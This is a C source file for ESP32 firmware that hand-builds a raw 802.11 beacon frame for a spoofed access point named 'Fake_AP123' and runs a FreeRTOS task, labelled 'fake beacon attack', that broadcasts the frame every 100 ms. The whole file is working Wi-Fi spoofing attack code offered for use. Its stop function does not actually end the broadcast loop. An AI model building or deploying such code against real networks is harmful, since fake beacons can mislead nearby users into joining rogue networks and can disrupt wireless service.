#include "fake_beacon.h"

TaskHandle_t fake_beacon_task_handle = NULL;
int fake_beacon_continue = 0;

uint8_t beacon_raw[] = {
  0x80, 0x00,                // Frame Control
  0x00, 0x00,                // Duration
  0xff, 0xff, 0xff, 0xff, 0xff, 0xff,  // Destination: Broadcast
  0xDE, 0xAD, 0xBE, 0xEF, 0x00, 0x01,  // Source: DE:AD:BE:EF:00:01
  0xDE, 0xAD, 0xBE, 0xEF, 0x00, 0x01,  // BSSID: DE:AD:BE:EF:00:01
  0x00, 0x00,                // Fragment & Sequence Number
  0x00, 0x00, 0x00, 0x00,    // Timestamp
  0x64, 0x00,              // Beacon Interval
  0x31, 0x04,                // Capability Info
  // SSID parameter set
  0x00,                      // Tag Number: SSID parameter set
  0x0A,                      // Tag Length: 10
  'F', 'a', 'k', 'e', '_', 'A', 'P', '1', '2', '3', // SSID: Fake_AP123
  // Supported Rates
  0x01,                      // Tag Number: Supported Rates
  0x08,                      // Tag Length: 8
  0x82, 0x84, 0x8b, 0x96, 0x0c, 0x12, 0x18, 0x24,
  // DS Parameter set
  0x03,                      // Tag Number: DS Parameter set
  0x01,                      // Tag Length: 1
  0x06,                      // Current Channel: 6
  // TIM
  0x05,                      // Tag Number: TIM
  0x04,                      // Tag Length: 4
  0x00,                      // DTIM Count
  0x01,                      // DTIM Period
  0x00,                      // Bitmap Control
  0x00                       // Bitmap
};

void attack() {
  while (1) {
    esp_err_t ret = esp_wifi_80211_tx(WIFI_IF_STA, beacon_raw, sizeof(beacon_raw), 0);
    if (ret != ESP_OK) {
        ESP_LOGE("ATTACK", "Failed to send raw 802.11 frame: %s", esp_err_to_name(ret));
    }
    vTaskDelay(pdMS_TO_TICKS(100));
  }
}

void start_fake_beacon() {
  if (fake_beacon_task_handle == NULL) {
    fake_beacon_continue = 1;
    BaseType_t result = xTaskCreate(
      (TaskFunction_t) attack,
      "fake beacon attack",
      4096,
      NULL,
      5,
      &fake_beacon_task_handle
    );

    if (result == pdPASS) {
      ESP_LOGI("TASK", "fake beacon task started");
    } else {
      ESP_LOGI("TASK", "fake beacon task failed to start");
    }
  } else {
    ESP_LOGI("TASK", "fake beacon task is already running");
  }
}

void stop_fake_beacon() {
  if (fake_beacon_task_handle != NULL) {
    fake_beacon_continue = 0;
    ESP_LOGI("TASK", "fake beacon task ended");
  } else {
    ESP_LOGI("TASK", "fake beacon task is not running");
  }
}

